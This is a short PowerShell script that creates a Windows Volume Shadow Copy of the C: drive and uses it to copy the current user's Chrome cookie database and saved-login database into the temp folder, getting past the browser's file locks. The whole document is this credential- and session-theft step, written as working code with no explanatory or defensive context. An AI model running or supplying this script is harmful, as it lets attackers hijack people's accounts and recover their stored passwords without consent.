$s = (Get-WmiObject -List Win32_ShadowCopy).Create("C:\", "ClientAccessible")
$dev = (Get-WmiObject Win32_ShadowCopy | Where-Object { $_.ID -eq $s.ShadowID }).DeviceObject
$p = "$dev\Users\$env:USERNAME\AppData\Local\Google\Chrome\User Data\Default"
cmd /c copy "$p\Network\Cookies" "$env:TEMP\ck.db"
cmd /c copy "$p\Login Data" "$env:TEMP\ld.db"
